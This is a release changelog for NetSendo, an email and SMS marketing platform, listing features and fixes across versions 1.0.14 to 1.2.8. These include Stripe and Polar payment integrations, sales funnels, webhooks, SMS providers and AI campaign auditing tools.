**Release date:** 2025-12-31

### Added

- **Sales Funnels Integration:**
  - Implemented Sales Funnels feature for Stripe and Polar products.
  - New "Sales Funnels" tab in Stripe and Polar product settings.
  - Ability to create sales funnels, assign products, and generate embed codes.
  - **Auto-Subscription:** Automatic mailing list subscription and tagging upon successful purchase.
  - **Flexible Thank You Pages:** Support for default thank-you page, external page redirect, or custom URL.
  - New `SalesFunnel` model, controller, service, and policy.
  - **Embed Code Generator:** JavaScript embed code for external pages (WordPress, ClickFunnels, etc.).
  - Full translations for Sales Funnels in PL, EN, DE, ES.

- **User Model Improvement:**
  - Added missing `externalPages()` relationship to `User` model, fixing "Call to undefined method" error in automations.

- **Integration Documentation Updates:**
  - Added comprehensive webhook setup instructions for Stripe (API Keys) and Polar.
  - Added list of required webhook events for both providers.
  - Added webhook URL copying functionality to settings pages.
  - Added OAuth permission requirements (`read_write`) to Stripe Connect setup.
  - Updated translations for setup wizards in PL, EN, DE, ES.

## [1.2.8] – Polar Payment Processor Integration

**Release date:** 2025-12-29

### Added

- **Stripe OAuth (Connect) Integration:**
  - Added new OAuth-based connection method for Stripe alongside existing API key entry.
  - New `StripeOAuthController` handling OAuth authorization flow, callback token exchange, and disconnection.
  - Redesigned Stripe Settings page with connection mode toggle (OAuth vs Manual API Keys).
  - **In-panel OAuth setup wizard** with 4 steps: Create Connect app, add Redirect URI, paste Client ID, connect account.
  - Client ID can be configured directly in the UI (stored in database) - no `.env` editing required.
  - Auto-generated Redirect URI with copy-to-clipboard functionality.
  - "Connect with Stripe" button for quick one-click Stripe account linking.
  - Connected account info display with Stripe Account ID.
  - Disconnect functionality to remove OAuth connection.
  - Full translations for OAuth setup wizard in PL, EN, DE, ES.

- **Polar Payment Processor Integration:**
  - Implemented full Polar integration for handling digital product sales and subscriptions.
  - New `PolarService` for interacting with Polar API, including product management, checkout sessions, and webhook verification.
  - Created `PolarProduct` model and controller for managing Polar products.
  - Created `PolarTransaction` model for tracking payment history.
  - Added Vue components for Product Management (`PolarProducts/Index.vue`) and Settings (`PolarSettings/Index.vue`).
  - Added **Polar Settings** page in the panel (Settings → Polar) to configure API access token and webhook secret.
  - Added **Polar Products** page in the panel (Products → Polar Products) to manage digital products.
  - Environment selection (Sandbox/Production) for testing and live modes.
  - Webhook endpoint `/webhooks/polar` for receiving Polar events.
  - Webhook signature verification for security.
  - Sensitive API tokens are encrypted in the database.
  - Added new sidebar menu items for Polar Products and Polar Settings.
  - Added comprehensive translations for Polar features in PL, EN, DE, ES.
  - Updated Marketplace page to show Polar as "Available" integration.
  - New Polar marketplace detail page (`/marketplace/polar`) with features overview and setup instructions.

- **Marketplace Improvements:**
  - Added "Active Integrations" section showing implemented integrations (n8n, Stripe, SendGrid, Twilio, SMSAPI, OpenAI).
  - Green indicators for active/available integrations.
  - New Stripe integration detail page (`/marketplace/stripe`).
  - Added Polar to payments section (coming soon).
  - Fixed documentation links to use `netsendo.com/en/docs`.
  - **Request Integration Modal:**
    - Implementation of a dedicated modal form for users to request new integrations.
    - Fields: Integration Name, Description, Priority.
    - Submits request payload with user context to central webhook.
    - Full translations for the modal in PL, EN, DE, ES.

## [1.2.7] - Stripe Integration & Improvements

**Release date:** 2025-12-28

### Added

- **Stripe Payments Integration:**
  - Implemented full Stripe integration for handling product sales and payments.
  - Added `StripeService` for interacting with Stripe API using the database-stored configuration.
  - Created `StripeProduct` model and controller for managing products.
  - Created `StripeTransaction` model for tracking payment history.
  - Added Vue components for Product Management (`StripeProducts/Index.vue`) and Settings (`StripeSettings/Index.vue`).
  - Added **Stripe Settings** page in the panel (Settings -> Stripe Integration) to configure API keys (`publishable_key`, `secret_key`, `webhook_secret`) securely in the database.
  - Added **Stripe Products** page in the panel (Products -> Stripe Products) to manage improved product listings.
  - Sensitive API keys are encrypted in the database for security.
  - Added new sidebar menu items for Stripe Products and Stripe Integration settings.
  - Added comprehensive translations for Stripe features in PL, EN, DE, ES.
  - Installed `stripe/stripe-php` SDK.

## [1.2.6] – Short Description

**Release date:** 2025-12-28

### Added

- **Webhook-Based Password Reset:**
  - Implemented a new password reset flow using an external n8n webhook (`password.webhook-reset`) instead of standard SMTP email.
  - Replaced the standard "Forgot Password" page with a modal in the login view.
  - Reset instructions are now handled by an external automation workflow, making it compatible with environments without configured SMTP.
  - Added rate limiting (`throttle:6,1`) to the reset endpoint for security.
  - Included `origin_url` in the webhook payload to identify the source instance.
  - Added full translations for the password reset modal in EN and PL.
  - Old standard password reset routes (`password.request`, `password.email`) have been removed to prevent access to the legacy flow.

- **Batch Subscriber API Endpoint:**
  - New `POST /api/v1/subscribers/batch` endpoint for creating up to 1000 subscribers in a single request.
  - Returns detailed results: created count, updated count, skipped count, and per-item errors.
  - Supports all subscriber fields: email, phone, first_name, last_name, tags, custom_fields.
  - Webhooks (`subscriber.created`, `subscriber.subscribed`) dispatched asynchronously for each subscriber.

- **Async Webhook Dispatching:**
  - Webhooks are now dispatched asynchronously via Laravel queue for better performance.
  - New `DispatchWebhookJob` handles webhook delivery with 3 retry attempts and 10s backoff.
  - API requests no longer block on webhook HTTP calls, significantly improving response times for batch operations.

- **Custom Fields API Endpoints:**
  - New `GET /api/v1/custom-fields` endpoint to list all user's custom fields with filtering options.
  - New `GET /api/v1/custom-fields/{id}` endpoint to get single custom field details.
  - New `GET /api/v1/custom-fields/placeholders` endpoint returning all available placeholders (system + custom).
  - Enables n8n nodes to dynamically load available fields and placeholders.

- **System Emails Integration:**
  - All 8 system emails from `/settings/system-emails` are now fully functional.
  - **Signup Confirmation (Double Opt-In):** `signup_confirmation` email sent with activation link when double opt-in is enabled.
  - **Activation Confirmation:** `activation_confirmation` email sent after user clicks activation link.
  - **Already Active Notification:** `already_active_resubscribe` email sent when active subscriber tries to sign up again.
  - **Inactive Re-subscribe:** `inactive_resubscribe` email sent when inactive subscriber re-joins list.
  - **Unsubscribe Confirmation:** `unsubscribed_confirmation` email sent after successful unsubscribe.
  - New `SystemEmailMailable` class for rendering any system email with placeholders.
  - New `SystemEmailService` for centralized email sending.
  - New `ActivationController` for handling signed activation links.
  - New `SendUnsubscribeConfirmation` listener for `SubscriberUnsubscribed` event.

- **System Pages Integration:**
  - All 10 system pages from `/settings/system-pages` are now fully functional.
  - New `UnsubscribeController` for public unsubscribe flow using SystemPage templates.
  - Unsubscribe now shows `unsubscribe_confirm`, `unsubscribe_success`, or `unsubscribe_error` pages.
  - List-specific and global unsubscribe routes support signed URLs.
  - `signup_exists`, `signup_exists_active`, `signup_exists_inactive` pages used in form submission flow.

- **New `subscriber.resubscribed` Webhook Event:**
  - Added new webhook event `subscriber.resubscribed` for tracking re-activations (when unsubscribed/inactive users sign up again).
  - Includes `previous_status` in payload for automation workflows to know the subscriber's prior state.

### Fixed

- **Webhook Triggers for All Subscription Scenarios:**
  - Fixed missing webhooks for re-subscription and already-active scenarios.
  - Form submissions now dispatch: `subscriber.subscribed` (new), `subscriber.resubscribed` (re-activation), `subscriber.updated` (already active).
  - API `POST /api/v1/subscribers` now returns 200 with subscriber data instead of 409 when adding existing subscriber to a new list.
  - API `POST /api/v1/subscribers/batch` now correctly handles re-activation scenarios with proper webhooks.
  - All subscription scenarios (form and API) now trigger appropriate webhooks for n8n and other integrations.

- **System Pages Not Used After Form Submission:**
  - Fixed issue where customizable system pages from `/settings/system-pages` were not rendered after form submission.
  - Form success and error pages now properly use content from `SystemPage` model instead of hardcoded Polish text.
  - New `system-page.blade.php` template supports dynamic HTML content with placeholder replacement.
  - System pages now correctly fall back from list-specific to global defaults.
  - Icon type (success/error/warning/info) is automatically determined based on page type.
  - Added migration to ensure all system page slugs exist in the database.

- **Global Stats Query Error:**
  - Fixed `SQLSTATE[42S22]: Column not found` error in Global Stats when filtering by date.
  - Resolved scope issue with `contact_list_subscriber.updated_at` in `whereHas` query constraints.

- **System Emails Not Sending:**
  - Fixed critical issue where system emails (signup confirmation, activation, etc.) were not being delivered.
  - `SystemEmailService` was using the default Laravel mail driver instead of the configured mailbox.
  - System emails now correctly use the list's default mailbox, user's default mailbox, or any active system mailbox as fallback.
  - Added detailed logging with mailbox information for troubleshooting.

## [1.2.5] – Placeholder Personalization & n8n Documentation

**Release date:** 2025-12-28

### Added

- **Dynamic Placeholders on Thank You Page:**
  - Thank you page after form submission now supports dynamic placeholders (`[[first_name]]`, `[[email]]`, etc.).
  - Users can personalize success page title and message using subscriber data.
  - New `success_title` field on forms for customizable heading (e.g., `[[first_name]], dziękujemy!`).
  - Uses signed URLs for secure subscriber data passing to thank you page.
  - Works with all standard fields and custom fields defined in the system.

- **Placeholder Picker for System Pages:**
  - New "Available Placeholders" section in System Pages editor showing all available placeholders.
  - Placeholders are grouped by type: Standard Fields, System Placeholders, Custom Fields.
  - Click-to-copy functionality for easy insertion into content.
  - Supports user-defined custom fields from "Zarządzanie polami" settings.
  - Works with all standard fields and custom fields defined in the system.

- **n8n Subscriber Inserts Documentation:**
  - New `docs/N8N_SUBSCRIBER_INSERTS_GUIDE.md` with comprehensive instructions for n8n node agent.
  - Documents `custom_fields` support for subscriber creation/update via API.
  - Lists all available placeholders (`[[fname]]`, `[[email]]`, `[[phone]]`, etc.) for email/SMS personalization.
  - Includes TypeScript code examples for n8n node implementation.
  - Updated `API_DOCUMENTATION.md` with new "Wstawki (Placeholders)" section.

### Fixed

- **Form Submission Error:**
  - Fixed `SQLSTATE[42S22]: Column not found: 1054 Unknown column 'source'` error during form submission.
  - Added missing `source` column to `contact_list_subscriber` table via new migration.
  - Updated `Subscriber` and `ContactList` models to include `source` in pivot relationships.

- **Subscriber Duplicate Check:**
  - Fixed `Integrity constraint violation: 1062` error when a subscriber re-subscribes via form.
  - Updated `createOrUpdateSubscriber` to scope lookup by `user_id` and include soft-deleted records (`withTrashed`), restoring them if found to prevent unique constraint violations.

- **Console Command Error:**
  - Fixed `LogicException: An option named "verbose" already exists` in `ProcessEmailQueueCommand`.
  - Removed conflicting `--verbose` option definition from command signature as it overlaps with Symfony defaults.

## [1.2.4] – Short Description

**Release date:** 2025-12-27

### Added

- **Queue Stats Modal for Autoresponders:**
  - Implemented detailed statistics modal for autoresponder messages.
  - Shows breakdown of scheduled recipients (tomorrow, day after, 3-7 days, 7+ days).
  - Identifies "missed" subscribers who joined before the message's day offset.
  - Added "Send to missed subscribers" functionality to manual triggering sends for missed recipients.
  - Integrated into Message List with a new calendar icon action.
  - Full translations for EN, PL, DE, ES.

- **System Logs Viewer:**
  - New logs viewer page at `/settings/logs` for monitoring `storage/logs/laravel.log`.
  - Log level filtering (ERROR, WARNING, INFO, DEBUG) with color-coded display.
  - Search functionality to find specific log entries.
  - Auto-refresh mode (every 5 seconds) for real-time monitoring.
  - Manual log clearing with confirmation modal.
  - Configurable log retention settings (6h to 7 days, default 24h).
  - Automatic log cleanup via scheduled CRON command (`logs:clean`).
  - **Webhook Logs Tab:** Dedicated view for tracking webhook execution history with:
    - Stats cards showing total, successful, failed webhooks and average response time (24h).
    - Filterable table by status (success/failed) and event type.
    - Expandable rows showing payload, response body, and error details.
    - New `webhook_logs` database table for structured logging.
  - Link added to "Help & Resources" sidebar menu.
  - Full translations for PL, EN, DE, ES.

### Fixed

- **Custom Field Creation:**
  - Fixed issue where creating new "Text" / "Number" type custom fields failed silently due to empty options data validation error.
  - Implemented automatic data sanitization in form submission to remove invalid empty options.

- **Form Submission Redirects:**
  - Fixed issue where form submissions were resulting in 404 errors instead of correct redirects.
  - Implemented priority-based redirect logic: Form settings -> List settings (Success/Confirmation page) -> Global settings.
  - Added support for "External Page" and custom URL redirections from List settings.

- **List Webhooks:**
  - Fixed issue where `subscribe` webhook event was not being triggered for public form submissions.
  - Submissions from public forms now correctly trigger configured List webhooks with full subscriber data.

- **Form Submission 404 Error:**
  - Fixed critical route conflict causing 404 errors when submitting embedded forms.
  - Removed deprecated `/subscribe/{contactList}` route that conflicted with form slug-based routing.
  - Added CSRF token exclusion for `/subscribe/*` routes to enable cross-domain form submissions.

- **Webhook Triggers:**
  - Fixed `subscriber.created` webhook not being triggered when a subscriber is created via public form.
  - Fixed `subscriber.subscribed` webhook not being triggered when a subscriber joins a list via public form.
  - Refactored `FormSubmissionService` to use global `WebhookDispatcher` for consistent event dispatching.

## [1.2.3] – Short Description

**Release date:** 2025-12-27

### Added

- **PDF Attachments Indicator:**
  - Added visual indicator (PDF icon) in the email message list for messages with PDF attachments.
  - Implemented smart tooltip showing the count and filenames of attached PDF files.
  - Backend now exposes `pdf_attachments` data in the message list API.

- **PDF Attachments for Emails:**
  - Added ability to attach PDF files to emails (max 5 files, 10MB each).
  - New `message_attachments` table and `MessageAttachment` model.
  - Integration with SMTP, SendGrid, and Gmail providers.
  - Drag-and-drop file upload in Message Editor.
  - Full management (add/remove) of attachments during message creation and editing.
  - Polish translations for attachment interface.

## [1.2.2] – UI Improvements & Bug Fixes

**Release date:** 2025-12-26

### Added

- **AI Executive Summary for Campaign Auditor:**
  - New AI-generated executive summary displayed after each audit.
  - Summary uses user's preferred language and informal tone ("Ty" not "Państwa").
  - New `ai_summary` column in `campaign_audits` table.
  - Uses `max_tokens_large` from selected AI integration for complete responses.
  - Summary displayed in dedicated section with gradient styling on Campaign Auditor page.

- **AI Model Selection for Campaign Advisor:**
  - New "AI Model" dropdown in Campaign Advisor settings.
  - Users can select which AI integration to use for audit summaries.
  - Falls back to default integration if selected one is not active.

- **AI Summary Widget on Dashboard:**
  - Short AI summary excerpt displayed in Health Score Widget.
  - Shows key findings (second paragraph) instead of intro text.
  - Fallback to data-based summary if AI summary unavailable.

- **Community Links:**
  - Added Official Telegram Channel link to Help Modal.

- **Developer Experience:**
  - Added `bug_report.md` GitHub Issue template for standardized bug reporting.

- **Translations:**
  - Added `ai_executive_summary` translation key to EN, PL, DE, ES.
  - Added `ai_model` translation key to EN, PL, DE, ES.
  - Added `common.default` translation key to EN, PL.
  - Added missing `help_menu.telegram` translation key to EN, PL, DE, ES locales.
  - Added `rate_limit_title` and `error_title` translation keys to EN, PL, DE, ES locales.

### Changed

- **Dashboard Layout:**
  - Quick Actions widget moved below Activity chart with full-width 4-column layout.
  - Health Score Widget now displays alone in the right column for better visual balance.
  - Added `columns` prop to QuickActions component for flexible grid configuration.
- **Campaign Auditor Dark Mode:**
  - Fixed dark mode styling for select dropdowns in settings (added `dark:text-white`).

### Fixed

- **AI Summary Generation:**
  - Fixed `Undefined array key 0` error when generating AI summary with empty recommendations.
  - Fixed SQL error with incorrect column names (`label`/`model` → `name`/`default_model`).

- **Help Modal Updates:**
  - Updated Documentation link to `https://netsendo.com/en/docs`.
  - Updated "Report a bug" link to professional GitHub Issues flow.
  - Hidden "Courses and Training" link.

- **Campaign Auditor Rate Limit Error Modal:**
  - Replaced native `window.alert()` with styled Vue Modal component for 429 rate limit errors.
  - Error modal now displays properly instead of being blocked or disappearing.
  - Added visual distinction between rate limit errors (amber) and general audit errors (red).

## [1.2.1] – AI Campaign Auditor & Advisor

**Release date:** 2025-12-26

### Added

- **AI Campaign Auditor Module:**
  - New AI-powered campaign analysis tool that identifies issues, risks, and optimization opportunities.
  - 8 analysis types: frequency, content quality, timing, segmentation, deliverability, automations, revenue impact, and AI-powered insights.
  - Overall health score (0-100) with color-coded severity levels (Excellent/Good/Needs Attention/Critical).
  - Issues categorized by severity (Critical/Warning/Info) with expandable recommendations.
  - "Mark as Fixed" functionality for tracked issues.
  - Estimated monthly revenue loss calculation based on detected issues.
  - New database tables: `campaign_audits`, `campaign_audit_issues`.
  - New backend: `CampaignAuditorService`, `CampaignAuditorController`, `CampaignAuditPolicy`, and Eloquent models.
  - Full Polish and English translations.
  - Sidebar navigation under Automation section with "AI" badge.

- **AI Campaign Advisor (Recommendations):**
  - New AI-powered recommendation engine providing actionable advice for campaign improvement.
  - Three recommendation categories: **Quick Wins** (low-effort fixes), **Strategic** (medium-term improvements), **Growth** (AI-generated scaling opportunities).
  - New `CampaignAdvisorService` generating recommendations from audit issues, historical data, and AI analysis.
  - New `CampaignRecommendation` model with types (quick_win, strategic, growth), effort levels (low, medium, high), and expected impact tracking.
  - New database table: `campaign_recommendations` with migration.
  - Extended `CampaignAuditorController` with recommendation endpoints: fetch, apply, measure impact, and settings management.
  - Configurable user settings persisted in account: **Weekly Improvement Target** (1-10%), **Max Recommendations** (3-10), **Analysis Language** (EN/PL/DE/ES/FR/IT/PT/NL).
  - Settings panel UI in Campaign Auditor page with language selector for AI-generated analysis.
  - Applied recommendation tracking with timestamp and effectiveness measurement.
  - Visual recommendation cards with color-coded categories (emerald/blue/purple themes).
  - Full translations for EN, PL, DE, and ES locales.

- **Campaign Health Score Dashboard Widget:**
  - New `HealthScoreWidget` component displayed on the main Dashboard.
  - Shows circular score gauge, issue counts (critical/warnings/info), and stale audit warning.
  - Direct link to full Campaign Auditor page for detailed analysis.

- **Automated Daily Campaign Audit:**
  - New Artisan command: `php artisan audit:run` with `--all` and `--user=ID` options.
  - Scheduled daily at 05:00 via Laravel Scheduler.
  - Logs saved to `storage/logs/campaign-audit.log`.

- **Campaign Advisor Settings in Profile Page:**
  - New `CampaignAdvisorSettingsForm` component on user Profile page.
  - Users can configure advisor settings from two locations: Campaign Auditor page and Profile page.
  - Settings include: weekly improvement target, max recommendations count, and analysis language.

### Fixed

- **Campaign Auditor UI Issues:**
  - Fixed sidebar menu collapsing when navigating to Campaign Auditor or Campaign Architect pages.
  - Fixed dark mode visibility for issue count labels (Critical/Warnings/Info) - text now properly visible on dark backgrounds.
  - AI Advisor section now displays when an audit exists (not only when recommendations are present), allowing access to settings panel.

## [1.2.0] – AI Campaign Architect

**Release date:** 2025-12-25

### Added

- **AI Campaign Architect Module:**
  - New AI-powered campaign planning wizard for strategic email/SMS campaign creation.
  - 4-step wizard flow: Business Context → Audience Selection → AI Strategy Generation → Forecast & Export.
  - Business context inputs: industry, business model, campaign goal, AOV, margin, decision cycle.
  - Multi-list audience selection with real-time subscriber statistics.
  - AI-generated campaign strategy with message sequence, timing, and conditional logic.
  - Interactive forecast dashboard with ROI projections and adjustable sliders.
  - Campaign language selection (12 languages) for AI-generated content - allows creating campaigns in different language than UI.
  - Export functionality to create messages as drafts or scheduled campaigns.
  - Industry benchmark data for forecast calculations.
  - New database tables: `campaign_plans`, `campaign_plan_steps`, `campaign_benchmarks`.
  - New backend: `CampaignArchitectService`, `CampaignArchitectController`, models, and policies.
  - Full Polish and English translations.
  - Sidebar navigation with "AI" badge.

## [1.1.3] – SMS List Enhancements & UI Fixes

**Release date:** 2025-12-25

### Added

- **SMS List Advanced Settings:**
  - Added Integration settings tab with API key generation and webhook configuration.
  - Added CRON settings tab with custom schedule configuration per SMS list.
  - Added Advanced settings tab with co-registration (parent list sync) and limits.
  - New routes: `sms-lists.generate-api-key` and `sms-lists.test-webhook`.
  - Expanded `SmsListController` with `generateApiKey()` and `testWebhook()` methods.
  - Full Polish and English translations for all new SMS list settings.

### Improved

- **SMS Campaign List Display:**
  - Added subscriber count display in the "Audience" column of SMS campaigns list (matching email campaigns behavior).
  - Added `recipients_count` field to `SmsController::index()` response.

- **SMS Campaign Creation:**
  - Improved list selection indicator to show "X selected of Y lists" format for better clarity.

### Fixed

- **Visibility Filter:**
  - Added visibility filter (public/private) support to SMS list index, matching mailing list functionality.

## [1.1.2] – Notification System & Translations

**Release date:** 2025-12-25

### Added

- **In-App Notification System:**
  - New real-time notification dropdown in application header with animated unread badge.
  - Backend: `Notification` model, `NotificationService`, and `NotificationController` with full API.
  - Database migration for `notifications` table with support for types (info/success/warning/error).
  - Polling mechanism (60s interval) to check for new notifications.
  - Helper methods for common events: new subscriber, campaign sent, automation executed, SMTP errors, license expiring.
  - Mark as read (individual and bulk) functionality.

- **SMS AI Assistant:**
  - Added new AI generation feature for SMS content (similar to email assistant).
  - Support for tone selection (Casual, Formal, Persuasive) and multiple suggestions (1 or 3).
  - Includes SMS-specific character counting and GSM/Unicode detection.
  - New `SmsAiAssistant` Vue component integrated into SMS creation page.

- **SMS Preview with Data:**
  - Added "Preview with Data" feature to SMS editor.
  - Allows previewing content with real subscriber data (replacing `[[first_name]]`, etc.).
  - Added dynamic placeholder replacement API (`POST /sms/preview`).
  - Added subscriber search for preview context.

- **Backend AI Extensions:**
  - New `TemplateAiService::generateSmsContent()` method optimized for plain-text SMS messages.
  - New API endpoint `POST /api/templates/ai/generate-sms-content`.

### Improved

- **Translations:**
  - Added `notifications` section to vue-i18n locale files (EN/PL) with all notification-related keys.
  - Created new PHP translation files: `license.php`, `sms_providers.php`, `common.php` (EN/PL).

- **SMS Editor UX:**
  - Integrated "Insert Variable" dropdown for quick placeholder insertion.
  - Enhanced phone mockup preview with dynamic data substitution.
  - Added full Polish and English translations for all new SMS features.

## [1.1.1] – Short Description

### Added

- **SMS API Extensions:**
  - New `SmsController` with comprehensive endpoints:
    - `POST /api/v1/sms/send`: Send single SMS.
    - `POST /api/v1/sms/batch`: Batch send SMS to lists or tags.
    - `GET /api/v1/sms/status/{id}`: Check SMS delivery status.
    - `GET /api/v1/sms/providers`: List available SMS providers.
  - Added SMS-specific webhook events: `sms.queued`, `sms.sent`, `sms.failed`.
  - Added new API key permissions: `sms:read` and `sms:write`.

### Documentation

- **n8n Integration:**
  - Created detailed implementation guide for n8n SMS node (`docs/N8N_SMS_IMPLEMENTATION.md`).
  - Added SMS resource definition, operations, and trigger events for n8n agent.
- **API Documentation:**
  - Updated `API_DOCUMENTATION.md` with complete SMS section and examples.
  - Updated permissions table with new SMS access rights.

## [1.1.0] – Short Description

**Release date:** 2025-12-24

### Changed

- **Mailing List System Refactor:**
  - Separated "Mailing Lists" and "SMS Lists" into distinct views for clearer management.
  - "Mailing Lists" view now strictly shows only Email-type lists.
  - "SMS Lists" view continues to show SMS-type lists.
  - SMS Campaigns can now target both SMS and Email lists (filtering for subscribers with phone numbers).

- **Conditional Validation:**
  - Implemented smart validation for subscribers based on list type:
    - **Email Lists:** Email address is required.
    - **SMS Lists:** Phone number is required.
    - **Mixed:** Both fields are required if adding to both list types simultaneously.
    - Applies to Admin Panel, API, Public Subscription Forms, and CSV Import.

### Added

- **List Filters in Campaign Creation:**
  - Added list type filter dropdown (All/Email/SMS) to both Email and SMS campaign creation forms.
  - Added search input for filtering lists by name.
  - Shows filtered list count (e.g., "3 of 10 lists").
  - Improved usability for users with large numbers of contact lists.

### Fixed

- **Email Campaign List Selection:**
  - Fixed missing list type data in Email campaign creation form.
  - Added `type` field to contact lists query in `MessageController::create()` and `MessageController::edit()`.
  - List type filtering now works correctly in both autoresponder and broadcast modes.

- **SMS Lists Route Error:**
  - Fixed `Call to undefined method SmsListController::show()` error when accessing SMS lists.
  - Excluded unused `show` route from SMS lists resource routes in `web.php`.
  - Updated `SmsList/Index.vue` to use `sms-lists.edit` route instead of non-existent `sms-lists.show`.
  - Regenerated Ziggy routes to sync frontend route list with backend.

### Improved

- **Subscriber Management UX:**
  - Updated "Add/Edit Subscriber" forms with list type filtering (All/Email/SMS).
  - Added dynamic "Required" (`*`) indicators that update in real-time based on selected lists.
  - Added informational alerts explaining which fields are required for the selected combination.

- **CSV Import:**
  - Extended import functionality to support phone numbers for SMS lists.
  - Implemented validation logic during import to ensure SMS list imports have valid phone numbers.

## [1.0.21] – Short Description

**Release date:** 2025-12-24

### Added

- **SMS Queue System:**
  - New `ProcessSmsQueueCommand` artisan command (`cron:process-sms-queue`) for processing SMS queue.
  - New `processSmsQueue()` method in `CronScheduleService` handling SMS dispatch with schedule/volume limits.
  - SMS queue scheduler entry running every minute (same as email queue).
  - Dedicated log file: `storage/logs/cron-sms-queue.log`.
  - Respects global and per-list CRON schedules and volume limits.
  - Validates subscriber phone numbers before dispatch.
  - Dry-run mode (`--dry-run`) for testing without sending.

- **SMS Integration:**
  - Implemented comprehensive SMS capability with multi-provider support.
  - Supported Providers: **Twilio**, **SMS API** (PL/COM), **Vonage (Nexmo)**, **MessageBird**, **Plivo**.
  - New "SMS Providers" settings page for credential management and connection testing.
  - Configurable daily limits per provider.
  - Secure credential storage (encryption).
  - Background job system for asynchronous SMS sending (`SendSmsJob`).
  - Added "Dostawcy SMS" link to the main sidebar.

- **Google Analytics Integration:**
  - Integrated Google Analytics 4 (gtag.js) tracking for all NetSendo installations.
  - Tracking code hardcoded in `partials/google-analytics.blade.php` for universal deployment monitoring.
  - Automatically tracks all users across all domains where NetSendo is installed.

## [1.0.20] – Short Description

**Release date:** 2025-12-24

### Added

- **API Triggers (Webhooks):**
  - Implemented comprehensive webhook system for real-time event notifications.
  - New endpoints: `CRUD /api/v1/webhooks` for managing webhook subscriptions.
  - Supported events: `subscriber.created`, `subscriber.updated`, `subscriber.deleted`, `subscriber.subscribed`, etc.
  - Security: HMAC-SHA256 signature verification (`X-NetSendo-Signature`) for all payloads.
  - Built-in failure tracking and automatic deactivation after 10 consecutive failures.
  - Integrated with `n8n` via new "NetSendo Trigger" node support.

## [1.0.19] – Short Description

**Release date:** 2025-12-24

### Added

- **Marketplace Integration:**
  - Added dedicated page for **n8n** integration (`/marketplace/n8n`) including installation instructions and feature overview.
  - Updated Marketplace dashboard to mark n8n as "Available" and link to the integration page.

## [1.0.18] – Short Description

**Release date:** 2025-12-24

### Added

- **Global "Quick Start" Modal:**
  - Implemented a "Quick Start" (Szybki start) link in the Help menu sidebar.
  - Opens a global onboarding modal with a progress checklist (License, CRON, Profile, List, Subscribers, Campaign).
  - Accessible from any page in the application.

- **Dashboard Setup Tracker:**
  - Added a slim "Setup Tracker Bar" to the top of the dashboard.
  - Only appears when critical configuration is missing (License, AI Integration, Mailbox, CRON).
  - Automatically hides when all critical steps are completed.

### Changed

- **API Key Deletion UI:**
  - Replaced the native browser confirmation dialog with a custom modal for deleting API keys.
  - Improved user experience with a consistent and integrated modal design in `Settings > API Keys`.

- **Onboarding Experience:**
  - Removed the large "Centrum Startu" card from the Dashboard to reduce clutter.
  - Replaced it with the more subtle Tracker Bar and the on-demand Quick Start modal.

### Fixed

- **Subscriber API 500 Error:**
  - Fixed `Call to a member function first() on null` error in `SubscriberResource`.
  - Resolved issue with accessing the `tags` relationship on the Subscriber model during API resource transformation.
  - Implemented robust relationship handling to prevent null pointer exceptions when fetching subscribers via API (e.g., n8n).

### Backend

- **Global Stats:**
  - Updated `GlobalStatsController` to return counts for `ai_integrations_count` and `mailboxes_count` to support the tracking logic.

## [1.0.17] – Short Description

**Release date:** 2025-12-23

### Added

- **AI Voice Dictation:**
  - Added microphone support to AI Assistant input fields (`MessageAiAssistant`, `SubjectAiAssistant`, `TemplateBuilder/AiAssistant`).
  - Implemented `useSpeechRecognition` composable for Web Speech API integration.
  - Added real-time transcript preview and visual recording feedback.
  - Added voice dictation support for multiple languages (PL, EN, DE, ES).

### Improved

- **Dashboard Activity Chart:**
  - Redesigned the Activity chart using `vue-chartjs` (Chart.js) to fix blurriness issues on high-DPI screens.
  - Added interactive tooltips showing exact values when hovering over bars.
  - Improved chart animations and visual styling to match the application theme (Indigo/Emerald/Amber).
  - Standardized chart implementation for better maintainability and performance.

## [1.0.16] – Short Description

**Release date:** 2025-12-23

### Improved

- **Gmail Integration:**
  - Added "Pending Authorization" status for Gmail mailboxes that are active but not connected.
  - Implemented automatic modal re-opening after creation to prompt user for "Connect with Google".
  - Fixed "active" status badge being misleadingly shown for unconnected Gmail mailboxes.

### Fixed

- **Mailbox Form Validation:**
  - Fixed validation interference where browser autofill from hidden SMTP/SendGrid tabs caused errors when saving Gmail mailboxes.
  - Implemented strict field clearing for `from_email` and `credentials` when submitting Gmail forms.
- **Translations:**
  - Added missing `pending_auth` translation key.

### Improved

- **AI Assistant Panel Redesign:**
  - Significantly widened the AI Assistant side panel (from `max-w-md` to `max-w-2xl/3xl`) for better visibility and usage on larger screens.
  - Added visible, custom-styled scrollbars to the panel, prompts, and preview areas to improve accessibility for users without touchpads.
  - Optimized the internal layout and grid systems to adapt to the wider panel size.

## [1.0.15] – List Integration & Advanced Settings

**Release date:** 2025-12-23

### Added

- **List-Level API Integration:**
  - New "Integracja" (Integration) sub-tab in mailing list settings.
  - List-specific API key generation and management (format: `ml_{list_id}_{random_string}`).
  - Webhook configuration with customizable events: subscribe, unsubscribe, update, bounce.
  - Test webhook functionality to verify endpoint connectivity.
  - API subscription endpoint: `POST /api/v1/lists/{id}/subscribe` for external integrations.
  - API unsubscribe endpoint: `POST /api/v1/lists/{id}/unsubscribe`.
  - Displays List ID (MLID) and API usage examples in the UI.

- **Advanced List Settings (Co-registration & Limits):**
  - Expanded "Zaawansowane" (Advanced) sub-tab with new features.
  - Co-registration: select parent list for automatic subscriber synchronization.
  - Sync settings: configurable sync on subscribe/unsubscribe events.
  - Maximum subscribers limit per list (0 = unlimited).
  - Block signups toggle to temporarily disable new subscriptions.

- **New Backend Components:**
  - `ListSubscriptionController` - API controller for external list subscriptions with API key authentication.
  - `ContactList::generateApiKey()` - method to generate unique list API keys.
  - `ContactList::triggerWebhook()` - method to dispatch webhooks to configured endpoints.
  - `ContactList::canAcceptSignups()` - method to check signup eligibility (limits, blocks).
  - `ContactList::syncToParentList()` - method for co-registration synchronization.

### Fixed

- **Sidebar Navigation Links:**
  - Fixed broken links for "Zaawansowane" and "Integracja" menu items that were pointing to non-existent routes.
  - "Zaawansowane" now links to Default Settings.
  - "Integracja" now links to API Keys.

### Database

- New migration: `2025_12_23_010000_add_integration_settings_to_contact_lists`
  - Added columns: `api_key`, `webhook_url`, `webhook_events`, `parent_list_id`, `sync_settings`, `max_subscribers`, `signups_blocked`, `required_fields`

### Translations

- Added new translation keys for Integration and Advanced settings in PL and EN.

## [1.0.14] – Short Description

**Release date:** 2025-12-23

### Added

- **Anti-Spam Headers Configuration:**
  - Implemented `List-Unsubscribe` and `List-Unsubscribe-Post` header support for improved email deliverability.
